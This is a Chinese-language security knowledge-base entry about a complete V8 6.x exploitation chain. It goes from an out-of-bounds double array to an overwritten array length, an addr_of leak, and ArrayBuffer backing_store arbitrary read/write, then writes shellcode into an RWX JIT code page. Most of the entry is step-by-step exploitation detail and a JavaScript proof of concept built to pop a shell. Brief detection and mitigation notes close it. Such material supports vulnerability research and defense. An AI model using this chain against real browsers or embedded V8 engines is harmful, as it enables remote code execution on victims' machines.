---
id: binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode
title: V8 6.x 完整提权链：越界 double 数组改写相邻 FixedArray length 得大范围 OOB，elements 数组泄对象地址，改 ArrayBuffer backing_store 任意读写，覆写 RWX JIT 代码页执行 shellcode
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-oob-double-array-length-overwrite-addrof-arraybuffer-backingstore-jit-rwx-shellcode
tags:
- v8
- browser
- turbofan
- oob
- addrof
- arraybuffer
- backing-store
- jit
- rwx
- shellcode
- pwn
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1200
  verified_at: '2026-12-14T00:30:11+08:00'
  notes: 已对照原文与图片核对：length改写为65535、elements数组addr_of、ArrayBuffer backing_store任意读写、JSFunction+0x38取RWX代码入口写shellcode全链与原文一致；未在本机复跑，偏移依赖具体版本
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode/
draft: false
kb_aliases:
- 越界 double 数组改相邻数组 length
- Smashed oob_array length to 65535
- elements 数组 addr_of
- ArrayBuffer backing_store 任意读写
- JSFunction 0x38 取 JIT 代码入口
- RWX JIT 页写 shellcode
---

## 一句话结论

在无指针压缩、JIT 代码页仍为 RWX 的 V8 6.x 上，从任意可控的 `PACKED_DOUBLE_ELEMENTS` 数组越界读写出发：用标记 double 扫描定位相邻数组 elements FixedArray 的 length 槽并写入 SMI 65535 的 double 编码（`1.39064994160909e-309`），把短距越界升级为大范围稳定 OOB；再用对象数组的 elements 槽做 `addr_of` 泄露对象地址；随后按 `byte_length` 相邻槽定位并改写 ArrayBuffer 的 `backing_store` 得到任意地址读写；最后从 `JSFunction+0x38` 读出 JIT 代码入口（RWX 页）地址，把 shellcode ArrayBuffer 的 `backing_store` 指向该页写入 shellcode，调用被 JIT 的函数即执行。

## 原理

- **为什么用 double 数组承载 OOB**：double elements 的每个槽就是原始 8 字节，读写不触发 elements kind 转换，也不会把值当 Smi 处理，可以直接按 64 位模式读写内存；用 SMI 数组越界读到堆对象指针会触发 debug 版 `Debug check failed: !IsSmi() == Internals::HasHeapObjectTag` 崩溃。写入 SMI 值时需先编码成 double：V8 中 Smi `v` 存储为 `v << 32`（高位 32 位），故 65535 对应 `0x0000FFFF00000000`，即 double `1.39064994160909e-309`。
- **改 length 得大范围 OOB**：同一函数内按固定顺序分配的数组，其 elements FixedArray 在堆上相邻。`FixedDoubleArray` 布局为 `[map][length(Smi)][elem0][elem1]...`；在越界 double 视图里扫描相邻数组写入的标记值（如第二个元素 6.6）得到下标 `i`，其 length 槽就在 `i-2`。把该 Smi 槽改写为 65535 后，该数组的 elements 视图声称有 65535 个槽，后续按 elements 长度做边界判断的访问即可稳定越界（脚本打印 `Smashed oob_array length to: 65535`）。
- **addr_of**：分配对象数组 `elements_array = [1337, {}, {}]`，先扫描 SMI 1337 的编码找到其 elements 槽偏移；把目标对象写入 `elements_array[0]` 后，用 OOB double 视图读同一槽，得到的就是带标记的对象指针。该版本无指针压缩，读回的是完整 64 位地址。
- **ArrayBuffer 任意读写**：ArrayBuffer 对象布局中 `byte_length` 之后紧跟 `backing_store` 指针；扫描 `byte_length`（如 `0x200`）的 Smi 编码找到偏移，`+1` 即 `backing_store` 槽。把目标地址写进该槽后，`new Uint32Array(arraybuffer)` 的访问就落在目标地址上；读 64 位时用 `accessor[1]`/`accessor[0]` 拼高/低 32 位，写 64 位时反向拆分。
- **RWX JIT 代码页**：旧版 V8 的 JIT 代码页是 RWX。`JSFunction` 偏移 `0x38` 处存放代码入口（instruction start）指针；`addr_of` 拿到 JIT 函数的 JSFunction 地址后 `read_64(addr + 0x38 - 1)`（减 1 去掉标记位）即得到 RWX 页上的代码入口地址。把 shellcode ArrayBuffer 的 `backing_store` 改写为该地址，用 `Uint8Array` 写入 shellcode，再调用该 JIT 函数，CPU 直接执行 shellcode 获得 shell。
- **为什么成立（本质）**：无指针压缩使对象指针可以直接当 double 泄露/写回；JIT 页 RWX 使「任意地址写」直接等价于「可执行内存写」。V8/Chrome 后来引入 W^X 使该路线失效，但 RWX Wasm 页与 ROP 仍是等价替代。
- **稳定性工程**：把 `int_to_smi`/`asDouble` 等辅助函数内联进热点函数会导致优化不足或去优化（`--trace-deopt` 可见 `out of bounds` 去优化），必须把目标 double 常量直接写进循环；去掉调试标志时用十万次循环调用替代 `%OptimizeFunctionOnNextCall`，并用 `i > 2`、`i == 0` 的嵌套 `if` 扰动循环体，避免 loop peeling 改变可利用形状；`--turbo-escape` 属默认行为可去掉，`--turbo-experimental` 的必要性来自 `ProcessCheckMaps` 的提前 return（见根因卡）。

## 触发条件

- 已有对 `PACKED_DOUBLE_ELEMENTS` 数组的可控越界读写（例如逃逸分析 Phi 类型缺陷、2+2=>5 常量折叠等 JIT 缺陷产生的 OOB）。
- 目标为无指针压缩、JIT 代码页 RWX 的 V8 6.x 构建（原文在 V8 6.2.0 上完整打通；W^X 之后需改用 RWX Wasm 页或 ROP）。
- 能在同一函数内按固定顺序分配 OOB 数组、受害数组、elements 数组、ArrayBuffer 等，使相对偏移稳定；偏移随版本与堆布局变化，需 `%DebugPrint` 与 gdb/pwndbg 现场确认。
- 受害数组必须是 double 数组；调试版可用 `--allow-natives-syntax`，真实利用用预热循环替代。

## 利用步骤

1. 用 JIT 缺陷取得对 double 数组 `initial_oob_array` 的越界读写，越界写下标由漏洞函数控制。
2. 在同函数内分配 `oob_array = new Array(20)` 并写入 `oob_array[0]=5.5; oob_array[1]=6.6;`，在越界视图里扫描 6.6 得到下标 `i`，把 `initial_oob_array[o.a]`（`o.a = i-2`）写成 `1.39064994160909e-309`，覆盖其 elements FixedArray 的 length 为 65535。
3. 分配 `elements_array = [1337, {}, {}]`，扫描 1337 得到 `elements_offset`；`addr_of(obj)`：`elements_array[0]=obj` 后读 `oob_array[elements_offset]`。
4. 分配 `arb_rw_arraybuffer = new ArrayBuffer(0x200)`，扫描 `0x200` 得偏移后 `+1` 得到 `backing_store` 槽；封装 `read_64/write_64`。
5. 预热 `jitme(val){return val+1}` 触发优化，`JIT_ptr = read_64(addr_of(jitme) + 0x38 - 1)`。
6. 分配 shellcode ArrayBuffer，扫描其 size 得到 `backing_store` 偏移；把 `JIT_ptr` 写入该槽，用 `Uint8Array` 写入 shellcode，调用 `jitme()` 执行。
7. 需要默认环境运行时，按「稳定性工程」替换调试标志与循环形状后重试。

## PoC

核心片段（基于 int64.js 一类 64 位辅助库；完整脚本需按目标版本实测偏移）：

```javascript
// 前置：initial_oob_array 为可越界读写的 double 数组，越界下标由漏洞函数返回
oob_array = new Array(20);
oob_array[0] = 5.5; oob_array[1] = 6.6;
// 扫描 6.6 得 i 后，经漏洞函数执行：
initial_oob_array[o.a] = 1.39064994160909e-309;   // o.a = i-2，把 length Smi 改为 65535

function find_offset_smi(val) {
    for (var i = 0; i < 5000; i++)
        if (oob_array[i] == new Int64(val << 32).to_double()) return i;
}
elements_array = [1337, {}, {}];
elements_offset = find_offset_smi(1337);
function addr_of(obj) {
    elements_array[0] = obj;
    return Int64.from_double(oob_array[elements_offset]);
}

arb_rw_arraybuffer = new ArrayBuffer(0x200);
array_buffer_backing_store_offset = find_offset_smi(0x200) + 1;
function read_64(addr) {
    oob_array[array_buffer_backing_store_offset] = new Int64(addr).to_double();
    let accessor = new Uint32Array(arb_rw_arraybuffer);
    return new Int64(undefined, accessor[1], accessor[0]);
}
function write_64(addr, value) {
    oob_array[array_buffer_backing_store_offset] = new Int64(addr).to_double();
    let accessor = new Uint32Array(arb_rw_arraybuffer);
    accessor[0] = value.low; accessor[1] = value.high;
}

function jitme(val) { return val + 1; }
for (var i = 0; i < 100000; i++) jitme(1);          // 触发优化
let JIT_ptr = read_64(addr_of(jitme).add(0x38 - 1)); // RWX 代码入口

shellcode_array_buffer = new ArrayBuffer(0x456);
shellcode_array_buffer_backing_store_offset = find_offset_smi(0x456) + 1;
oob_array[shellcode_array_buffer_backing_store_offset] = JIT_ptr.to_double();
new Uint8Array(shellcode_array_buffer).set(SHELLCODE); // 写入 /bin/sh shellcode
jitme();                                              // 执行 shellcode
```

说明：偏移 `0x38`、`0x200/0x456` 的 size 扫描与 backing_store `+1` 关系来自该版本对象布局实测；不同 V8 版本需重新确认。

## 变体与关联

- **变体**：不直接改 `backing_store`，也可伪造 FixedDoubleArray/ArrayBuffer 结构或用 FakeObj 构造假 TypedArray，改其 data_ptr 得到任意读写（指针压缩版本常用）。
- **变体**：W^X 后 JIT 页不可写，可改打 Wasm RWX 页（覆写 Wasm 实例跳转表/代码）或用任意读写泄露 libc 后栈上 ROP 调 `mprotect`。
- **关联**：[[binary-pwn-browser-v8-escape-analysis-mergefields-phi-type-checkbounds-oob]]（本链的 OOB 来源）、[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]]（另一种「撑大 length」路线，只到 addrof/fakeobj）、[[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]]（JSTypedArray data_ptr 任意读写）、[[binary-pwn-browser-v8-arb-rw-libc-environ-stack-rop-mprotect-shellcode]]（无 RWX/Wasm 时的 ROP 替代）、[[binary-pwn-browser-jsc-boxdouble-purifynan-fakeobj-jit-rwx]] 与 [[binary-pwn-browser-webkit-cve-2020-9802-arithnegate-cse-oob-jit-shellcode]]（其他 JS 引擎上的同类「OOB→任意读写→JIT 代码页」链）。
- **边界**：所有偏移（`0x38`、length 槽相对位置、backing_store `+1`）依赖具体版本与堆布局；生产 Chrome 有沙箱与 W^X，本链只适用于进程内代码执行阶段或老版本/嵌入式 V8。

## 检测与防御

- **修复/缓解**：升级 V8/Chrome 获得 W^X 与指针压缩，使 JIT 页不可写、指针不可直接泄露；开启 V8 沙箱与站点隔离，降低渲染进程 RCE 的收益。
- **检测**：监控 JSArray/elements length 出现异常大值（如 65535 等远大于实际分配）、同一脚本大量循环预热触发 JIT、RWX 页上出现写入后立即调用的行为；浏览器侧可关注崩溃报告中 `RepresentationChangerError` 一类优化器 Fatal error 的异常聚集。
- **调试与验证**：用 `%DebugPrint` 确认 elements FixedArray 布局与 length 槽位置、ArrayBuffer 的 `byte_length/backing_store` 相邻关系、JSFunction 的 code 指针偏移；用 pwndbg `vmmap` 确认 JIT 页权限（rwx）与 `telescope` 确认 `+0x38` 处为 `push rbp` 等代码入口特征。
- **代码审计**：JS 引擎侧无通用运行时检测，重点在优化器状态失效类缺陷的修补与回归测试；嵌入式 V8 应禁用 natives 语法并保持与上游同步。
